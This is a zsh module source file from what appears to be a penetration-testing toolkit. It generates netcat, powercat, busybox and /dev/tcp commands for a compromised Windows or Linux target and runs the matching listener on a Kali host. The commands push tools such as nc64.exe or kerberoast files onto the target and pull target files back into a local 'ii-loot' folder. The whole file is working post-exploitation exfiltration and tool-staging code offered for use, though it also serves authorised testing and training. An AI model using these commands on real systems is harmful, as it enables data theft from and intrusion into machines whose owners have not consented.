# ii-module: fast-nc-cmdgen
# description: Netcat file delivery; generates target nc commands and runs a local listener

ii_fnc_resolve_var() {
  # Non-empty lowercase shell parameter first, then the live tmux ii_ value.
  local name="$1" val=''
  val="${(P)name:-}"
  if [[ -z "$val" && -n "${TMUX:-}" && $+commands[tmux] -eq 1 ]]; then
    val="$(tmux show-environment "ii_${name}" 2>/dev/null)" || val=''
    val="${val#ii_${name}=}"
  fi
  REPLY="$val"
}

ii_fnc_port_status() {
  # Exit codes: 0 free, 2 in use (EADDRINUSE), 3 permission denied (EACCES), 4 other.
  python3 -c '
import socket, sys
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    sock.bind(("0.0.0.0", int(sys.argv[1])))
except OSError as exc:
    if exc.errno == 98:
        sys.exit(2)
    if exc.errno == 13:
        sys.exit(3)
    sys.exit(4)
finally:
    sock.close()
' "$1"
}

ii_fnc_pick_port() {
  # status is a read-only zsh special parameter; use port_status instead. The nc
  # default list is intentionally non-contiguous (common nc/reverse-shell ports).
  local wanted="${1:-}" port port_status=0 reasons=''
  if [[ -n "$wanted" ]]; then
    ii_fnc_port_status "$wanted" || port_status=$?
    case "$port_status" in
      0) REPLY="$wanted"; return 0 ;;
      2) print -u2 -- "ii: fast-nc-cmdgen: port $wanted is already in use"; return 1 ;;
      3) print -u2 -- "ii: fast-nc-cmdgen: cannot bind port $wanted (permission denied)"; return 1 ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: cannot bind port $wanted"; return 1 ;;
    esac
  fi
  for port in 443 1234 4444 8000 8888 9000 9001 9002 9003 9004; do
    port_status=0
    ii_fnc_port_status "$port" || port_status=$?
    case "$port_status" in
      0) REPLY="$port"; return 0 ;;
      2) reasons+="${reasons:+, }$port in use" ;;
      3) reasons+="${reasons:+, }$port permission denied" ;;
      *) reasons+="${reasons:+, }$port unavailable" ;;
    esac
  done
  print -u2 -- "ii: fast-nc-cmdgen: no free port in 443,1234,4444,8000,8888,9000-9004 (${reasons})"
  return 1
}

# Build one target command. $1 shell, $2 method, $3 dir (up=target receives /
# down=target sends), $4 mode (kl=kali listens / tl=target listens), $5 nc_path,
# $6 lhost, $7 port, $8 file (target path). REPLY = the target-side command.
ii_fnc_target_cmd() {
  local shell="$1" method="$2" dir="$3" mode="$4" nc="$5" lhost="$6" port="$7" file="$8"
  if [[ "$mode" == tl ]]; then
    # Target listens; Kali dials it. Only listen-capable methods apply.
    local bin="$nc"
    [[ "$method" == busybox ]] && bin="busybox nc"
    if [[ "$dir" == up ]]; then REPLY="${bin} -l -p ${port} > ${file}"
    else REPLY="${bin} -l -p ${port} < ${file}"; fi
    return 0
  fi
  # KLTC: target connects to lhost. Download adds -q 0 so the sender quits on
  # stdin EOF (traditional nc does not half-close); verified on Kali nc v1.10.
  local inner
  if [[ "$dir" == up ]]; then inner="${nc} ${lhost} ${port} > ${file}"
  else inner="${nc} -q 0 ${lhost} ${port} < ${file}"; fi
  case "${shell}/${method}" in
    cmd/nc|bash/nc) REPLY="$inner" ;;
    cmd/power) REPLY="powershell.exe -NoProfile -Command \"${inner}\"" ;;
    powershell/nc) REPLY="cmd /c \"${inner}\"" ;;
    powershell/powercat)
      if [[ "$dir" == up ]]; then REPLY="powercat.exe -c ${lhost} -p ${port} -o ${file}"
      else REPLY="powercat.exe -c ${lhost} -p ${port} -i ${file}"; fi ;;
    bash/devtcp)
      if [[ "$dir" == up ]]; then REPLY="cat > ${file} < /dev/tcp/${lhost}/${port}"
      else REPLY="cat ${file} > /dev/tcp/${lhost}/${port}"; fi ;;
    bash/busybox)
      if [[ "$dir" == up ]]; then REPLY="busybox nc ${lhost} ${port} > ${file}"
      else REPLY="busybox nc -q 0 ${lhost} ${port} < ${file}"; fi ;;
    *) return 1 ;;
  esac
  return 0
}

# Build the per-shell transfer-method catalog for a direction and mode. Sets
# II_FNC_CATALOG to LABEL<TAB>COMMAND entries in display order.
ii_fnc_build_catalog() {
  local shell="$1" dir="$2" mode="$3" nc="$4" lhost="$5" port="$6" file="$7"
  typeset -g II_FNC_CATALOG=()
  local -a methods=()
  local method cmd
  if [[ "$mode" == tl ]]; then
    methods=(nc busybox)
  else
    case "$shell" in
      cmd) methods=(nc power) ;;
      powershell) methods=(nc powercat) ;;
      bash) methods=(nc devtcp busybox) ;;
    esac
  fi
  for method in "${methods[@]}"; do
    ii_fnc_target_cmd "$shell" "$method" "$dir" "$mode" "$nc" "$lhost" "$port" "$file" || continue
    cmd="$REPLY"
    II_FNC_CATALOG+=("${method}"$'\t'"${cmd}")
  done
}

# Run the Kali-side backend. $1 dir, $2 mode, $3 port, $4 lhost, $5 rhost,
# $6 lfile, $7 outfile, $8 bytes, $9 base (target filename). KLTC listens; TLKC
# dials rhost and retries until the target listener accepts (a refused connect
# fails before any data flows, so the wait is safe).
ii_fnc_run_backend() {
  local dir="$1" mode="$2" port="$3" lhost="$4" rhost="$5" lfile="$6" outfile="$7" bytes="$8" base="$9"
  (( $+commands[nc] )) || { print -u2 -- 'ii: fast-nc-cmdgen: required command not found: nc'; return 1; }
  if [[ "$mode" == kl ]]; then
    if [[ "$dir" == up ]]; then
      # -q 0: quit after the file is fully sent (stdin EOF); the target receiver
      # exits on the resulting EOF. Ctrl-C aborts at any time.
      print -r -- "sending ${lfile##*/} (${bytes} bytes) on 0.0.0.0:${port}; listener auto-exits after transfer; verify the target file is ${bytes} bytes"
      nc -l -p "$port" -q 0 <"$lfile"
    else
      # The target command carries -q 0 so the sender quits after sending; this
      # listener then exits on the resulting EOF. Ctrl-C aborts at any time.
      print -r -- "receiving ${base} into ${outfile} on 0.0.0.0:${port}; both sides auto-exit when the transfer finishes"
      nc -l -p "$port" -q 0 >"$outfile"
    fi
    return $?
  fi
  if [[ "$dir" == up ]]; then
    print -r -- "connecting to ${rhost}:${port} (waiting for target listener; Ctrl-C to abort)..."
    until nc -q 0 "$rhost" "$port" <"$lfile" 2>/dev/null; do sleep 1; done
    print -r -- "sent ${bytes} bytes to ${rhost}:${port}"
  else
    print -r -- "connecting to ${rhost}:${port} (waiting for target listener; Ctrl-C to abort)..."
    until nc -q 0 "$rhost" "$port" >"$outfile" 2>/dev/null; do sleep 1; done
    print -r -- "received ${base} into ${outfile}"
  fi
}

ii_fnc_loot_name() {
  # $1 dir, $2 base filename; REPLY = next free path using uploadserver's "(N)" scheme.
  local dir="$1" base="$2" stem ext candidate n=0
  stem="${base%.*}"
  ext="${base##*.}"
  [[ "$stem" == "$base" ]] && ext=''
  candidate="${dir}/${base}"
  while [[ -e "$candidate" ]]; do
    n=$((n+1))
    if [[ -n "$ext" && "$ext" != "$base" ]]; then
      candidate="${dir}/${stem} (${n}).${ext}"
    else
      candidate="${dir}/${base} (${n})"
    fi
  done
  REPLY="$candidate"
}

ii_fnc_upload() {
  # Storage locals use _val suffixes so they do not shadow the globals that
  # ii_fnc_resolve_var looks up dynamically.
  local shell_type='' nc_path_val='' lfile_val='' rdir_val='' lport_val='' pic=0 pic_keyword='' connect=0
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --nc-path) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --nc-path needs a value'; return 2; }; nc_path_val="$2"; shift ;;
      --lfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lfile needs a value'; return 2; }; lfile_val="$2"; shift ;;
      --rdir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --rdir needs a value'; return 2; }; rdir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      --pic) pic=1; if (( $# > 1 )) && [[ "$2" != --* ]]; then pic_keyword="$2"; shift; fi ;;
      --connect) connect=1 ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: unknown upload option: $1"; return 2 ;;
    esac
    shift
  done
  local mode=kl
  (( connect )) && mode=tl
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-nc-cmdgen: usage: ii m fast-nc-cmdgen upload --shell (cmd|powershell|bash) [--nc-path PATH] [--lfile P] [--rdir D] [--lport N] [--pic [KEYWORD]] [--connect]'
      return 2 ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  # KLTC: target connects to Kali, so lhost is required. TLKC: Kali dials the
  # target, so rhost (target IP) is required instead.
  local lhost_val='' rhost_val=''
  if [[ "$mode" == kl ]]; then
    ii_fnc_resolve_var lhost
    lhost_val="$REPLY"
    [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }
  else
    ii_fnc_resolve_var rhost
    rhost_val="$REPLY"
    [[ -n "$rhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: rhost is not set (target IP for --connect); use ii s rhost <ip>'; return 1; }
  fi

  # nc_path is optional; default by shell. Only the nc/power methods reference it.
  if [[ -z "$nc_path_val" ]]; then
    ii_fnc_resolve_var nc_path
    nc_path_val="$REPLY"
  fi
  case "$shell_type" in
    cmd|powershell) [[ -n "$nc_path_val" ]] || nc_path_val='nc.exe' ;;
    bash) [[ -n "$nc_path_val" ]] || nc_path_val='nc' ;;
  esac

  if [[ -z "$lfile_val" ]]; then
    ii_fnc_resolve_var lfile
    lfile_val="$REPLY"
  fi
  if [[ -z "$lfile_val" ]]; then
    if ii_zsh_pick_local_file fast-nc-cmdgen 'nc64:nc64*.exe' 'nc32:nc32*.exe' 'kerberoas:kerberoast*'; then
      lfile_val="$REPLY"
    else
      print -u2 -- 'ii: fast-nc-cmdgen: no file selected'
      return 1
    fi
  fi
  [[ -f "$lfile_val" ]] || { print -u2 -- "ii: fast-nc-cmdgen: lfile is not a regular file: $lfile_val"; return 1; }
  local file_name="${lfile_val##*/}"

  local rdir_from_default=0
  if [[ -z "$rdir_val" ]]; then
    ii_fnc_resolve_var rdir
    rdir_val="$REPLY"
  fi
  if [[ -z "$rdir_val" ]]; then
    case "$shell_type" in
      cmd) rdir_val='%TEMP%' ;;
      powershell) rdir_val='$env:temp' ;;
      bash) rdir_val='/tmp' ;;
    esac
    rdir_from_default=1
  fi
  if (( rdir_from_default )) && [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
    print -r -- "target rdir: $rdir_val"
    if ii_pick_read_line 'confirm [Enter] or type new value> '; then
      [[ -n "$REPLY" ]] && rdir_val="$REPLY"
    fi
  fi

  local rfile rd
  case "$shell_type" in
    cmd|powershell) rfile="${rdir_val%\\}\\${file_name}" ;;
    bash)
      rd="${rdir_val%/}"
      [[ -n "$rd" ]] || rd='/'
      rfile="$rd/${file_name}"
      ;;
  esac

  # KLTC probes the local port (Kali listens). TLKC: the listener is on the
  # target, so a local bind test is meaningless; use an explicit lport or 443.
  local port
  if [[ "$mode" == tl ]]; then
    if [[ -n "$lport_val" ]]; then port="$lport_val"; else port=443; fi
  else
    ii_fnc_pick_port "$lport_val" || return 1
    port="$REPLY"
  fi

  local bytes header entry picked
  bytes="$(wc -c <"$lfile_val" | tr -d '[:space:]')"

  ii_fnc_build_catalog "$shell_type" up "$mode" "$nc_path_val" "$lhost_val" "$port" "$rfile"

  if (( pic )); then
    ii_pick_method fast-nc-cmdgen "$pic_keyword" "${II_FNC_CATALOG[@]}" || return $?
    picked="$REPLY"
    if ii_zsh_clip_copy "$picked"; then print -r -- "copied ${II_PICK_METHOD_LABEL} to clipboard"
    else print -u2 -- 'ii: fast-nc-cmdgen: clipboard copy failed; command follows'; print -r -- "$picked"; fi
  else
    case "$shell_type" in
      cmd) header='[ Windows ]' ;;
      powershell) header='[ PowerShell ]' ;;
      bash) header='[ Bash ]' ;;
    esac
    if ii_zsh_color_enabled; then
      print -r -- $'\e[35m'"$header"$'\e[0m'
    else
      print -r -- "$header"
    fi
    for entry in "${II_FNC_CATALOG[@]}"; do print -r -- "${entry#*$'\t'}"; done
  fi

  ii_fnc_run_backend up "$mode" "$port" "$lhost_val" "$rhost_val" "$lfile_val" '' "$bytes" "$file_name"
}

ii_fnc_download() {
  local shell_type='' nc_path_val='' rfile_val='' ldir_val='' lport_val='' pic=0 pic_keyword='' connect=0
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --nc-path) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --nc-path needs a value'; return 2; }; nc_path_val="$2"; shift ;;
      --rfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --rfile needs a value'; return 2; }; rfile_val="$2"; shift ;;
      --ldir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --ldir needs a value'; return 2; }; ldir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      --pic) pic=1; if (( $# > 1 )) && [[ "$2" != --* ]]; then pic_keyword="$2"; shift; fi ;;
      --connect) connect=1 ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: unknown download option: $1"; return 2 ;;
    esac
    shift
  done
  local mode=kl
  (( connect )) && mode=tl
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-nc-cmdgen: usage: ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) [--nc-path PATH] [--rfile P] [--ldir D] [--lport N] [--pic [KEYWORD]] [--connect]'
      return 2 ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val='' rhost_val=''
  if [[ "$mode" == kl ]]; then
    ii_fnc_resolve_var lhost
    lhost_val="$REPLY"
    [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }
  else
    ii_fnc_resolve_var rhost
    rhost_val="$REPLY"
    [[ -n "$rhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: rhost is not set (target IP for --connect); use ii s rhost <ip>'; return 1; }
  fi

  if [[ -z "$nc_path_val" ]]; then
    ii_fnc_resolve_var nc_path
    nc_path_val="$REPLY"
  fi
  case "$shell_type" in
    cmd|powershell) [[ -n "$nc_path_val" ]] || nc_path_val='nc.exe' ;;
    bash) [[ -n "$nc_path_val" ]] || nc_path_val='nc' ;;
  esac

  if [[ -z "$rfile_val" ]]; then
    ii_fnc_resolve_var rfile
    rfile_val="$REPLY"
  fi
  [[ -n "$rfile_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: rfile is required (target file path); use --rfile PATH'; return 1; }

  # A bare filename is joined with the shell-default target dir, confirmed when interactive.
  local rdir_default=''
  case "$shell_type" in
    cmd) rdir_default='%TEMP%' ;;
    powershell) rdir_default='$env:temp' ;;
    bash) rdir_default='/tmp' ;;
  esac
  # */* (not */) so absolute paths are not mistaken for bare filenames.
  if [[ "$rfile_val" != */* && "$rfile_val" != *\\* ]]; then
    case "$shell_type" in
      cmd|powershell) rfile_val="${rdir_default}\\${rfile_val}" ;;
      bash) rfile_val="${rdir_default}/${rfile_val}" ;;
    esac
    if [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
      print -r -- "target rfile: $rfile_val"
      if ii_pick_read_line 'confirm [Enter] or type new value> '; then
        [[ -n "$REPLY" ]] && rfile_val="$REPLY"
      fi
    fi
  fi

  local base="${rfile_val##*/}"
  base="${base##*\\}"

  if [[ -z "$ldir_val" ]]; then
    ii_fnc_resolve_var ldir
    ldir_val="$REPLY"
  fi
  if [[ -z "$ldir_val" ]]; then
    ldir_val="$(pwd)/ii-loot"
  fi

  local port
  if [[ "$mode" == tl ]]; then
    if [[ -n "$lport_val" ]]; then port="$lport_val"; else port=443; fi
  else
    ii_fnc_pick_port "$lport_val" || return 1
    port="$REPLY"
  fi

  mkdir -p -- "$ldir_val" || { print -u2 -- "ii: fast-nc-cmdgen: cannot create ldir: $ldir_val"; return 1; }
  ii_fnc_loot_name "$ldir_val" "$base"
  local outfile="$REPLY"

  local header entry picked
  ii_fnc_build_catalog "$shell_type" down "$mode" "$nc_path_val" "$lhost_val" "$port" "$rfile_val"

  if (( pic )); then
    ii_pick_method fast-nc-cmdgen "$pic_keyword" "${II_FNC_CATALOG[@]}" || return $?
    picked="$REPLY"
    if ii_zsh_clip_copy "$picked"; then print -r -- "copied ${II_PICK_METHOD_LABEL} to clipboard"
    else print -u2 -- 'ii: fast-nc-cmdgen: clipboard copy failed; command follows'; print -r -- "$picked"; fi
  else
    case "$shell_type" in
      cmd) header='[ Windows ]' ;;
      powershell) header='[ PowerShell ]' ;;
      bash) header='[ Bash ]' ;;
    esac
    if ii_zsh_color_enabled; then
      print -r -- $'\e[35m'"$header"$'\e[0m'
    else
      print -r -- "$header"
    fi
    for entry in "${II_FNC_CATALOG[@]}"; do print -r -- "${entry#*$'\t'}"; done
  fi

  ii_fnc_run_backend down "$mode" "$port" "$lhost_val" "$rhost_val" '' "$outfile" '' "$base"
}

ii_module_fast_nc_cmdgen_run() {
  local subcommand="${1:-}"
  if [[ -z "$subcommand" ]]; then
    print -r -- 'usage: ii m fast-nc-cmdgen upload   --shell (cmd|powershell|bash) [--nc-path PATH] [--lfile P] [--rdir D] [--lport N] [--pic [KEYWORD]] [--connect]'
    print -r -- '       ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) [--nc-path PATH] [--rfile P] [--ldir D] [--lport N] [--pic [KEYWORD]] [--connect]'
    return 0
  fi
  shift
  case "$subcommand" in
    upload) ii_fnc_upload "$@" ;;
    download) ii_fnc_download "$@" ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unknown subcommand: $subcommand"; return 2 ;;
  esac
}
